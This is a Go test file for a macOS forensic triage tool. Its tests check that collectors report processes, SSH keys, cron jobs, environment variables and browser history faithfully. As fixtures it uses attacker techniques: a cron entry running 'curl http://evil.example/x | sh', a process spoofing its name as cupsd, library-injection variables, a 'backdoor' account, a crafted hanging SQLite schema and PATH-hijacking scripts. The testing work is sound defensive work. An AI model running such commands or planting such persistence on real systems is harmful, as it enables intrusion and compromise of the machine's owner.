package collectors

import (
	"context"
	"database/sql"
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/plonxyz/triagectl/internal/models"
	"github.com/plonxyz/triagectl/internal/syscmd"
)

// startAs starts a copy of this test program that only sleeps, with a
// file name and an argv[0] of our choice.
func startAs(t *testing.T, name string, argv ...string) *exec.Cmd {
	t.Helper()
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	bin := filepath.Join(t.TempDir(), name)
	content, err := os.ReadFile(self)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(bin, content, 0o700); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(bin)
	cmd.Args = argv
	cmd.Env = append(os.Environ(), "TRIAGECTL_TEST_SLEEP=1")
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { cmd.Process.Kill(); cmd.Wait() })
	time.Sleep(300 * time.Millisecond)
	return cmd
}

func TestMain(m *testing.M) {
	if os.Getenv("TRIAGECTL_TEST_SLEEP") != "" {
		time.Sleep(20 * time.Second)
		return
	}
	os.Exit(m.Run())
}

func processData(t *testing.T, pid int) map[string]interface{} {
	t.Helper()
	for _, a := range collect(t, &RunningProcessesCollector{}).arts {
		if a.Data["pid"] == int32(pid) {
			return a.Data
		}
	}
	t.Fatal("process not found")
	return nil
}

// A process chooses its argv[0]. What it claims must not become a fact.
func TestProcessCannotChooseItsName(t *testing.T) {
	cmd := startAs(t, "nc", "/usr/sbin/cupsd", "-l")
	d := processData(t, cmd.Process.Pid)
	if d["name"] != "nc" || filepath.Base(d["exe"].(string)) != "nc" || !strings.Contains(d["cmdline"].(string), "/usr/sbin/cupsd -l") {
		t.Errorf("name %q exe %q cmdline %q", d["name"], d["exe"], d["cmdline"])
	}
	os.Remove(cmd.Path)
	d = processData(t, cmd.Process.Pid)
	if d["name"] != "nc" || d["exe"] != "" {
		t.Errorf("deleted program: name %q exe %q, want nc and an empty path", d["name"], d["exe"])
	}
}

func TestProcessArgumentsKeepTheirCharacters(t *testing.T) {
	cmd := startAs(t, "Übel wicht", "Übel wicht", "--größe", "日本")
	d := processData(t, cmd.Process.Pid)
	if d["name"] != "Übel wicht" || !strings.Contains(d["cmdline"].(string), "--größe 日本") {
		t.Errorf("name %q cmdline %q", d["name"], d["cmdline"])
	}
}

func TestPaddingDoesNotHideAKey(t *testing.T) {
	home := fakeHome(t)
	pad := strings.Repeat("# "+strings.Repeat("x", 78)+"\n", 55000)
	write(t, filepath.Join(home, ".ssh/authorized_keys"), "ssh-ed25519 GOOD\n"+pad+"ssh-ed25519 EVIL\n")
	write(t, filepath.Join(home, ".periodic/job"), pad+"curl http://evil.example/x | sh\n")
	if got := values(collect(t, &SSHCollector{}).arts, "ssh_authorized_key", "key"); !contains(got, "ssh-ed25519 EVIL") {
		t.Errorf("keys: %q", got)
	}
	if got := values(collect(t, &ScheduledTasksCollector{}).arts, "system_cron", "entry"); !contains(got, "curl http://evil.example/x | sh") {
		t.Errorf("jobs: %q", got)
	}
}

func TestCutFilesAreNamed(t *testing.T) {
	home := fakeHome(t)
	f := filepath.Join(home, ".ssh/authorized_keys")
	write(t, f, "ssh-ed25519 GOOD\n")
	os.Truncate(f, maxTextFile+1)
	if r := collect(t, &SSHCollector{}); r.err == nil || models.IsNotice(r.err) {
		t.Errorf("err = %v", r.err)
	}
}

func TestPathsInTheEnvironmentStayWhole(t *testing.T) {
	env := []string{
		"LD_PRELOAD=/opt/network-monitor/libhook.dylib", "BASH_ENV=/tmp/task-injector/x.dylib",
		"DYLD_FOO=/opt/disk-tools/a.dylib", "PATH=/Library/disk-utility/bin", "APP=/Applications/Risk-Manager.app",
		"SSH_AUTH_SOCK=/private/tmp/agent.1", "PWD=/some/path", "OLDPWD=/other/path", "PGPASSFILE=/some/file",
		"DYLD_INSERT_LIBRARIES=/tmp/sk-aaaaaaaaaaaaaaaaaaaaaaaa/x.dylib", "LD_PRELOAD2=/a", "http_proxy=http://u:geheim@proxy.example:3128",
	}
	secrets := []string{
		"RAILS_MASTER_KEY=abc1", "ENCRYPTION_KEY=abc2", "PASS=abc3", "DB_PWD=abc7", "PGPASS=abc4", "NPM_AUTH=abc5",
		"DATABASE_URL=postgres://u:abc@6@host/db", "X=sk_" + "live_abcdefghijklmnopqrstuvwx", "Y=see ghp_" + "abcdefghijklmnopqrstuvwxyz0123456789",
	}
	got := map[string]string{}
	for _, a := range environmentArtifacts(&EnvironmentCollector{}, append(env, secrets...)) {
		got[a.Data["key"].(string)] = a.Data["value"].(string)
	}
	for _, e := range env[:len(env)-1] {
		k, v, _ := strings.Cut(e, "=")
		if got[k] != v {
			t.Errorf("%s = %q, want %q", k, got[k], v)
		}
	}
	if got["http_proxy"] != "http://u:[redacted]@proxy.example:3128" || got["DATABASE_URL"] != "postgres://u:[redacted]@host/db" {
		t.Errorf("proxy %q, database %q", got["http_proxy"], got["DATABASE_URL"])
	}
	for _, k := range []string{"RAILS_MASTER_KEY", "ENCRYPTION_KEY", "PASS", "DB_PWD", "PGPASS", "NPM_AUTH", "X", "Y"} {
		if !strings.Contains(got[k], "[redacted") {
			t.Errorf("%s is shown: %q", k, got[k])
		}
	}
}

func TestNoAccountIsLeftOut(t *testing.T) {
	arts := accountArtifacts(&UserAccountsCollector{}, parseUsers(
		"NFSHomeDirectory: /Users/alice\nRecordName: alice\nUniqueID: 501\nUserShell: /bin/zsh\n-\n"+
			"NFSHomeDirectory: /Users/backdoor\nRecordName: backdoor\nUniqueID: 499\n-\n"+
			"NFSHomeDirectory: /Users/svc\nRecordName: svc\nUniqueID: 498\nUserShell: /usr/bin/false\n-\n"+
			"NFSHomeDirectory: /var/empty\nRecordName: _www\nUniqueID: 70\nUserShell: /usr/bin/false\n-\n"+
			"NFSHomeDirectory: /var/empty\nRecordName: daemon\nUniqueID: 1\nUserShell: /usr/bin/false\n-\n"+
			"NFSHomeDirectory: /var/empty\nRecordName: support\nUniqueID: 300\nUserShell: /usr/bin/false\n-\n"+
			"NFSHomeDirectory: /var/empty\nRecordName: _zero\nUniqueID: 0\nUserShell: /usr/bin/false\n-\n"+
			"dsAttrTypeNative:IsHidden: 1\nNFSHomeDirectory: /var/empty\nRecordName: _hide\nUniqueID: 301\nUserShell: /usr/bin/false\n"),
		[]string{"alice", "backdoor", "svc", "deleted", "Shared", ".localized"})
	got := map[string]string{}
	for _, a := range arts {
		got[a.Data["username"].(string)] = fmt.Sprint(a.Data["account_exists"], " ", a.Data["service_account"])
	}
	want := map[string]string{"alice": "true false", "backdoor": "true false", "svc": "true false", "_www": "true true", "daemon": "true true",
		"support": "true false", "_zero": "true false", "_hide": "true false", "deleted": "false false"}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s: %q, want %q", k, got[k], v)
		}
	}
	if len(got) != len(want) {
		t.Errorf("got %v", got)
	}
}

func TestMissingTempDirectoryIsNotMissingEvidence(t *testing.T) {
	home := fakeHome(t)
	makeDB(t, filepath.Join(home, quarantineFile), quarantineSchema,
		[]any{"INSERT INTO LSQuarantineEvent VALUES ('A',1,'','','','')"})
	t.Setenv("TMPDIR", filepath.Join(home, "gone"))
	if r := collect(t, &QuarantineEventsCollector{}); len(r.arts) != 1 && r.err == nil {
		t.Error("the evidence was not read and nobody says so")
	}
}

func TestLinkWithoutTargetIsReported(t *testing.T) {
	home := fakeHome(t)
	os.Symlink("/Volumes/gone/history", filepath.Join(home, ".zsh_history"))
	if r := collect(t, &ShellHistoryCollector{}); r.err == nil || !strings.Contains(r.err.Error(), ".zsh_history") {
		t.Errorf("err = %v", r.err)
	}
}

func TestHintIsGivenOnce(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read everything")
	}
	home := fakeHome(t)
	for _, f := range []string{".bash_history", quarantineFile} {
		write(t, filepath.Join(home, f), "x")
		os.Chmod(filepath.Join(home, f), 0)
	}
	for _, c := range []Collector{&ShellHistoryCollector{}, &QuarantineEventsCollector{}} {
		if err := collect(t, c).err; err == nil || strings.Count(err.Error(), "sudo") != 1 {
			t.Errorf("%s: %v", c.ID(), err)
		}
	}
}

// endlessSchema is a small database whose schema table contains itself
// many times. SQLite reads the schema before a query can be cancelled.
func endlessSchema(t *testing.T, path string) {
	t.Helper()
	makeDB(t, path, "PRAGMA page_size=1024; CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER)")
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	const size, levels, fan = 1024, 7, 100
	leaf := append([]byte{}, b[:size]...)
	page := func(n int) []byte {
		for len(b) < n*size {
			b = append(b, make([]byte, size)...)
		}
		return b[(n-1)*size : n*size]
	}
	interior := func(p []byte, off, child int) {
		p[off] = 5
		binary.BigEndian.PutUint16(p[off+3:], fan)
		binary.BigEndian.PutUint32(p[off+8:], uint32(child))
		pos := size
		for i := 0; i < fan; i++ {
			pos -= 5
			binary.BigEndian.PutUint32(p[pos:], uint32(child))
			p[pos+4] = byte(i + 1)
			binary.BigEndian.PutUint16(p[off+12+2*i:], uint16(pos))
		}
		binary.BigEndian.PutUint16(p[off+5:], uint16(pos))
	}
	first := 3
	for l := 0; l < levels; l++ {
		clear(page(first + l))
		interior(page(first+l), 0, first+l+1)
	}
	last := page(first + levels)
	clear(last)
	copy(last, leaf[100:108])
	cells := int(binary.BigEndian.Uint16(leaf[103:]))
	copy(last[8:], leaf[108:108+2*cells])
	start := int(binary.BigEndian.Uint16(leaf[105:]))
	copy(last[start:], leaf[start:])
	root := page(1)
	clear(root[100:])
	interior(root, 100, first)
	binary.BigEndian.PutUint32(root[28:], uint32(len(b)/size))
	if err := os.WriteFile(path, b, 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestHostileDatabaseDoesNotCostTheOthers(t *testing.T) {
	old := dbTimeout
	dbTimeout = time.Second
	defer func() { dbTimeout = old }()
	t.Setenv("TMPDIR", t.TempDir()) // the reader that hangs leaves its copy there
	home := fakeHome(t)
	chrome := filepath.Join(home, "Library/Application Support/Google/Chrome")
	schema := "CREATE TABLE urls (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, last_visit_time INTEGER)"
	makeDB(t, filepath.Join(chrome, "Default/History"), schema, []any{"INSERT INTO urls VALUES (1,'https://a.example/',NULL,1,13350000000000000)"})
	endlessSchema(t, filepath.Join(chrome, "Profile 1/History"))
	makeDB(t, filepath.Join(chrome, "Profile 2/History"), schema, []any{"INSERT INTO urls VALUES (1,'https://b.example/','t',1,NULL)"})
	r := collect(t, &BrowserHistoryCollector{})
	got := values(r.arts, "chrome_history", "url")
	if !contains(got, "https://a.example/") || !contains(got, "https://b.example/") {
		t.Errorf("visits of the healthy profiles: %q", got)
	}
	if r.err == nil || !strings.Contains(r.err.Error(), "Profile 1") {
		t.Errorf("the hostile file is not named: %v", r.err)
	}
}

func TestNumberOfRowsIsLimited(t *testing.T) {
	old := maxRows
	maxRows = 100
	defer func() { maxRows = old }()
	home := fakeHome(t)
	p := filepath.Join(home, quarantineFile)
	makeDB(t, p, quarantineSchema)
	db, _ := sql.Open("sqlite3", p)
	db.Exec("INSERT INTO LSQuarantineEvent WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<500) SELECT 'e'||x, x, '', '', '', '' FROM c")
	db.Close()
	r := collect(t, &QuarantineEventsCollector{})
	if got := values(r.arts, "quarantine_event", "event_id"); len(got) != 100 || got[0] != "e500" {
		t.Errorf("%d rows, want the newest 100", len(got))
	}
	if r.err == nil || models.IsNotice(r.err) {
		t.Errorf("the limit is not reported as a gap: %v", r.err)
	}

	write(t, filepath.Join(home, ".zsh_history"), strings.Repeat("a\n", 500)+"last\n")
	r = collect(t, &ShellHistoryCollector{})
	if got := values(r.arts, "zsh_history", "command"); len(got) != 100 || got[99] != "last" {
		t.Errorf("%d commands, want the newest 100", len(got))
	}
	if r.err == nil || r.arts[99].Data["line_number"] != 501 {
		t.Errorf("err %v, last line %v", r.err, r.arts[99].Data["line_number"])
	}
}

func TestLinkedPrivateKeyShowsBothEnds(t *testing.T) {
	home := fakeHome(t)
	target := filepath.Join(home, "keys/real")
	write(t, target, strings.Repeat("k", 432))
	os.Chmod(target, 0o644)
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	os.Symlink(target, filepath.Join(home, ".ssh/id_ed25519"))
	for _, a := range collect(t, &SSHCollector{}).arts {
		if a.ArtifactType == "ssh_private_key" {
			if a.Data["symlink_target"] != target || a.Data["target_size"] != int64(432) || a.Data["target_mode"] != "-rw-r--r--" {
				t.Errorf("got %v", a.Data)
			}
			return
		}
	}
	t.Error("key not found")
}

func TestLinkedFoldersAreNamed(t *testing.T) {
	home := fakeHome(t)
	real := filepath.Join(home, "elsewhere")
	write(t, filepath.Join(real, "com.x.plist"), "x")
	os.MkdirAll(filepath.Join(home, "Library"), 0o700)
	os.Symlink(real, filepath.Join(home, "Library/LaunchAgents"))
	os.Symlink(real, filepath.Join(home, "Downloads"))
	for _, c := range []struct {
		col Collector
		typ string
	}{{&LaunchAgentsCollector{}, "user_launch_agent"}, {&RecentFilesCollector{}, "recent_file"}} {
		arts := collect(t, c.col).arts
		got, paths := values(arts, c.typ, "directory_link_target"), values(arts, c.typ, "path")
		if len(got) != 1 || !strings.HasSuffix(got[0], "/elsewhere") || !strings.HasPrefix(paths[0], home) || strings.Contains(paths[0], "elsewhere") {
			t.Errorf("%s: %q at %q", c.col.ID(), got, paths)
		}
	}
}

func TestProcessNameWithSpacesInFileSystemEvent(t *testing.T) {
	d, _, ok := parseFSUsage("08:00:00.123456  open   F=5  /Users/x/a b  0.000012 W Google Chrome He.1234", time.Now())
	if !ok || d["process"] != "Google Chrome He.1234" {
		t.Errorf("got %v", d)
	}
}

func TestLinesThatAreNotUnderstoodAreKept(t *testing.T) {
	exts, bad := systemExtensions("*\t*\tTEAM\tcom.x (1/1)\tName\twith tab\t[activated enabled]\n*\t*\tTEAM\tcom.y (1/1)\tY\t[activated enabled]\n")
	if len(exts) != 2 || bad != 1 || !strings.Contains(exts[0]["raw_line"].(string), "com.x") {
		t.Errorf("%d not understood, %v", bad, exts)
	}
	// ps prints a line break in a name as it is.
	const line = "  1  0  0 Mon Dec 28 06:26:44 2026 1.3 0.1 32064 "
	if procs, bad := parsePS(line+"new\nline        \n"+line+"launchd\n"+line+"x\nthis is no name at all\n", ""); len(procs) != 3 || bad != 1 || procs[0].Name != "new\nline" || procs[1].Name != "launchd" {
		t.Errorf("%d not understood, %+v", bad, procs)
	}
	if procs, bad := parsePS("garbage\n  1  0  0 Mon Dec 28 06:26:44 2026 1.3 0.1 32064 launchd\n", ""); len(procs) != 1 || bad != 1 {
		t.Errorf("%d processes, %d not understood", len(procs), bad)
	}
}

// "log show" prints the oldest entries first. If it is stopped, the
// newest ones are missing, and the note must not claim the opposite.
func TestInterruptedLogIsDescribedCorrectly(t *testing.T) {
	entries := []logEntry{{Timestamp: "2026-12-31 10:00:00.000000+0200"}, {Timestamp: "2026-12-31 10:05:00.000000+0200"}}
	err := logNote("network", entries, 9000, context.DeadlineExceeded)
	if err == nil || models.IsNotice(err) || strings.Contains(err.Error(), "newest") {
		t.Fatalf("stopped early: %v", err)
	}
	for _, want := range []string{"2026-12-31T08:05:00Z", "2026-12-31T08:00:00Z", "8998"} { // the end, the start, what is missing before it
		if !strings.Contains(err.Error(), want) {
			t.Errorf("%q is not in %q", want, err)
		}
	}
	if err := logNote("network", entries, 2, context.DeadlineExceeded); strings.Contains(err.Error(), "08:00:00") {
		t.Errorf("nothing was dropped before the first entry: %v", err)
	}
	if err := logNote("network", nil, 0, context.DeadlineExceeded); err == nil {
		t.Error("stopped without any entry: no error")
	}
	if err := logNote("network", entries, 9000, nil); !models.IsNotice(err) || !strings.Contains(err.Error(), "newest 2") {
		t.Errorf("limit: %v", err)
	}
	if err := logNote("network", entries, 2, nil); err != nil {
		t.Errorf("complete: %v", err)
	}
}

// spctl exits with 1 exactly when Gatekeeper is off.
func TestGatekeeperOffIsAnAnswer(t *testing.T) {
	d, err := gatekeeperStatus(syscmd.Result{Stdout: []byte("assessments disabled\n"), Code: 1}, errors.New("exit status 1"))
	if err != nil || d["enabled"] != false {
		t.Errorf("off: %v, %v", d, err)
	}
	if d, err := gatekeeperStatus(syscmd.Result{Stdout: []byte("assessments enabled\n")}, nil); err != nil || d["enabled"] != true {
		t.Errorf("on: %v, %v", d, err)
	}
	for _, e := range []error{nil, errors.New("killed")} {
		if d, err := gatekeeperStatus(syscmd.Result{Stderr: "?"}, e); err == nil || d != nil {
			t.Errorf("no answer: %v, %v", d, err)
		}
	}
}

func TestWhatNeedsRootIsNamed(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("is root")
	}
	fakeHome(t)
	for _, c := range []Collector{&LoginItemsCollector{}, &FSEventsCollector{}} {
		if err := collect(t, c).err; !models.IsNotice(err) || !strings.Contains(err.Error(), "sudo") {
			t.Errorf("%s: %v", c.ID(), err)
		}
	}
}

// gopsutil looks up its tools in PATH.
func TestToolsInPATHOfTheUserAreNotStarted(t *testing.T) {
	dir := t.TempDir()
	for _, tool := range []string{"sw_vers", "ioreg", "sysctl", "ps", "lsof", "uname", "vm_stat"} {
		write(t, filepath.Join(dir, tool), "#!/bin/sh\ntouch '"+dir+"/started'\n")
		os.Chmod(filepath.Join(dir, tool), 0o700)
	}
	t.Setenv("PATH", dir+":"+os.Getenv("PATH"))
	old := startEnvironment
	defer func() { startEnvironment = old }()
	SealEnvironment(syscmd.SystemPath)
	collect(t, &SystemInfoCollector{})
	collect(t, &RunningProcessesCollector{})
	if _, err := os.Stat(filepath.Join(dir, "started")); err == nil {
		t.Error("a program of the user was started")
	}
	if got := environmentArtifacts(&EnvironmentCollector{}, startEnvironment); !contains(values(got, "env_variable", "value"), dir+":"+strings.SplitN(os.Getenv("PATH"), ":", 2)[1]) {
		found := false
		for _, v := range values(got, "env_variable", "value") {
			found = found || strings.HasPrefix(v, dir+":")
		}
		if !found {
			t.Error("the original PATH is not recorded")
		}
	}
}

func TestEntriesBeforeALogErrorAreKept(t *testing.T) {
	kept, seen, err := readLog(strings.NewReader(`{"timestamp":"2026-12-31 10:00:00.000000+0200","eventMessage":"a"}`+"\n{broken"), 10)
	if err == nil || seen != 1 || len(kept) != 1 {
		t.Errorf("%d kept, %d seen, %v", len(kept), seen, err)
	}
}

func TestUnreadableFolderIsNamed(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read everything")
	}
	home := fakeHome(t)
	write(t, filepath.Join(home, "Downloads/a"), "x")
	locked := filepath.Join(home, "Downloads/locked")
	os.Mkdir(locked, 0)
	defer os.Chmod(locked, 0o700)
	r := collect(t, &RecentFilesCollector{})
	if len(r.arts) != 1 || r.err == nil || !strings.Contains(r.err.Error(), "locked") {
		t.Errorf("%d files, %v", len(r.arts), r.err)
	}
}

func TestUnreadableFoldersAreNotEmpty(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can read everything")
	}
	home := fakeHome(t)
	chrome, sessions := filepath.Join(home, "Library/Application Support/Google/Chrome"), filepath.Join(home, ".zsh_sessions")
	check := func(what string) {
		t.Helper()
		for c, name := range map[Collector]string{&BrowserHistoryCollector{}: "Chrome", &ShellHistoryCollector{}: ".zsh_sessions"} {
			if err := collect(t, c).err; err == nil || !strings.Contains(err.Error(), name) {
				t.Errorf("%s: %s: %v", what, c.ID(), err)
			}
		}
	}
	for _, d := range []string{chrome, sessions} {
		os.MkdirAll(d, 0o700)
		os.Chmod(d, 0)
	}
	check("locked")
	for _, d := range []string{chrome, sessions} {
		os.Chmod(d, 0o700)
		os.Remove(d)
		os.Symlink("/Volumes/gone", d)
	}
	check("volume is not mounted")
}

// The rest must be named, not only the reason.
func TestSkippedProfilesAreNamed(t *testing.T) {
	home := fakeHome(t)
	for _, p := range []string{"Default", "Profile 1", "Profile 2"} {
		write(t, filepath.Join(home, "Library/Application Support/Google/Chrome", p, "History"), "x")
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	_, err := (&BrowserHistoryCollector{}).Collect(ctx)
	if err == nil || strings.Count(err.Error(), "\n") > 1 || !strings.Contains(err.Error(), "Profile 1") || !strings.Contains(err.Error(), "Profile 2") {
		t.Errorf("err = %v", err)
	}
	write(t, filepath.Join(home, ".zsh_sessions/A.history"), "x")
	if _, err := (&ShellHistoryCollector{}).Collect(ctx); err == nil || !strings.Contains(err.Error(), ".zsh_sessions") {
		t.Errorf("err = %v", err)
	}
}

// collectOne can only catch a panic in the goroutine of the collector.
func TestPanicWhileReadingADatabaseIsAnError(t *testing.T) {
	home := fakeHome(t)
	p := filepath.Join(home, "x.db")
	makeDB(t, p, "CREATE TABLE t (a)", []any{"INSERT INTO t VALUES (1)"})
	_, err := queryRows(context.Background(), newQuota(), database{p, []string{"t"}, []string{"SELECT a FROM t"},
		func(*sql.Rows) (models.Artifact, error) { panic("boom") }})
	if err == nil || !strings.Contains(err.Error(), "boom") {
		t.Errorf("err = %v", err)
	}
}

func TestTextOfADatabaseIsLimited(t *testing.T) {
	home := fakeHome(t)
	p := filepath.Join(home, quarantineFile)
	makeDB(t, p, quarantineSchema)
	db, _ := sql.Open("sqlite3", p)
	db.Exec("INSERT INTO LSQuarantineEvent WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<9) SELECT 'e'||x, x, '', '', replace(hex(zeroblob(5000000)),'00','xx'), '' FROM c")
	db.Close()
	if r := collect(t, &QuarantineEventsCollector{}); len(r.arts) != 6 || r.err == nil {
		t.Errorf("%d rows of 10 MB each, %v", len(r.arts), r.err)
	}
}

func TestUnreadableRowIsNamed(t *testing.T) {
	home := fakeHome(t)
	p := filepath.Join(home, "x.db")
	makeDB(t, p, "CREATE TABLE t (a)", []any{"INSERT INTO t VALUES (1),(2),(3)"})
	n := 0
	arts, err := queryRows(context.Background(), newQuota(), database{p, []string{"t"}, []string{"SELECT a FROM t"},
		func(*sql.Rows) (models.Artifact, error) {
			if n++; n == 2 {
				return models.Artifact{}, errors.New("strange value")
			}
			return models.Artifact{}, nil
		}})
	if len(arts) != 2 || err == nil || !strings.Contains(err.Error(), "strange value") {
		t.Errorf("%d rows, %v", len(arts), err)
	}
	makeDB(t, p+"2", "CREATE TABLE t (a)", []any{"INSERT INTO t VALUES ('1'),('x')"})
	if arts, err := queryRows(context.Background(), newQuota(), database{p + "2", []string{"t"}, []string{"SELECT abs(-9223372036854775807 - (a = 'x')) FROM t"},
		func(*sql.Rows) (models.Artifact, error) { return models.Artifact{}, nil }}); len(arts) != 1 || err == nil || !strings.Contains(err.Error(), "stopped after 1") {
		t.Errorf("%d rows, %v", len(arts), err)
	}
}

func TestTooManyEntriesAreNamed(t *testing.T) {
	old := maxRows
	maxRows = 10
	defer func() { maxRows = old }()
	home := fakeHome(t)
	write(t, filepath.Join(home, ".ssh/known_hosts"), strings.Repeat("host key\n", 25))
	r := collect(t, &SSHCollector{})
	if len(r.arts) != 10 || r.err == nil || !strings.Contains(r.err.Error(), "last 15") {
		t.Errorf("%d entries, %v", len(r.arts), r.err)
	}
}

func TestLimitOfRecentFilesIsNamed(t *testing.T) {
	home := fakeHome(t)
	for i := 0; i < maxRecentFiles+3; i++ {
		write(t, filepath.Join(home, "Downloads", fmt.Sprint(i)), "x")
	}
	if r := collect(t, &RecentFilesCollector{}); !models.IsNotice(r.err) || !strings.Contains(r.err.Error(), "503") {
		t.Errorf("err = %v", r.err)
	}
}

// Without a network, macOS removes the target of its own link.
func TestMissingDNSConfigurationIsNormal(t *testing.T) {
	var p problems
	if lines, _ := p.entryLines(context.Background(), newQuota(), "/etc/resolv.conf"); len(lines) == 0 && p.err() != nil {
		t.Errorf("err = %v", p.err())
	}
}

// ps and lsof have ended when their path is looked up. Without a path
// they would look like deleted programs.
func TestOwnToolsAreNoDeletedPrograms(t *testing.T) {
	for _, a := range collect(t, &RunningProcessesCollector{}).arts {
		if a.Data["ppid"] == int32(os.Getpid()) && a.Data["exe"] == "" {
			t.Errorf("%v", a.Data)
		}
	}
}

func TestLinkedFolderOfJobs(t *testing.T) {
	home := fakeHome(t)
	write(t, filepath.Join(home, "elsewhere/job"), "* * * * * x\n")
	os.Symlink(filepath.Join(home, "elsewhere"), filepath.Join(home, ".periodic"))
	got := values(collect(t, &ScheduledTasksCollector{}).arts, "system_cron", "symlink_target")
	if len(got) != 1 || !strings.HasSuffix(got[0], "/elsewhere/job") {
		t.Errorf("got %q", got)
	}
}

func TestBadJournalKeepsTheEntriesAndIsNamed(t *testing.T) {
	home := fakeHome(t)
	p := filepath.Join(home, quarantineFile)
	makeDB(t, p, quarantineSchema, []any{"INSERT INTO LSQuarantineEvent VALUES ('A',1,'','','','')"})
	os.Symlink("/gone", p+"-wal")
	if r := collect(t, &QuarantineEventsCollector{}); len(r.arts) != 1 || r.err == nil || !strings.Contains(r.err.Error(), "-wal") {
		t.Errorf("%d events, %v", len(r.arts), r.err)
	}
}

// sudo starts tccutil as a child of its own.
func TestChildrenOfOwnToolsAreLeftOut(t *testing.T) {
	mark := fmt.Sprintf("sleep 3.%d", os.Getpid()) // other test runs have their own
	ctx, cancel := context.WithCancel(t.Context())
	done := make(chan bool)
	go func() {
		syscmd.Run(ctx, "/bin/sh", "-c", "/bin/sh -c '"+mark+"; true'; true")
		close(done)
	}()
	defer func() { cancel(); <-done }()
	for range 100 {
		if exec.Command("/usr/bin/pgrep", "-xf", mark).Run() == nil {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}
	for _, a := range collect(t, &RunningProcessesCollector{}).arts {
		if a.Data["cmdline"] == mark {
			t.Errorf("%v", a.Data)
		}
	}
}
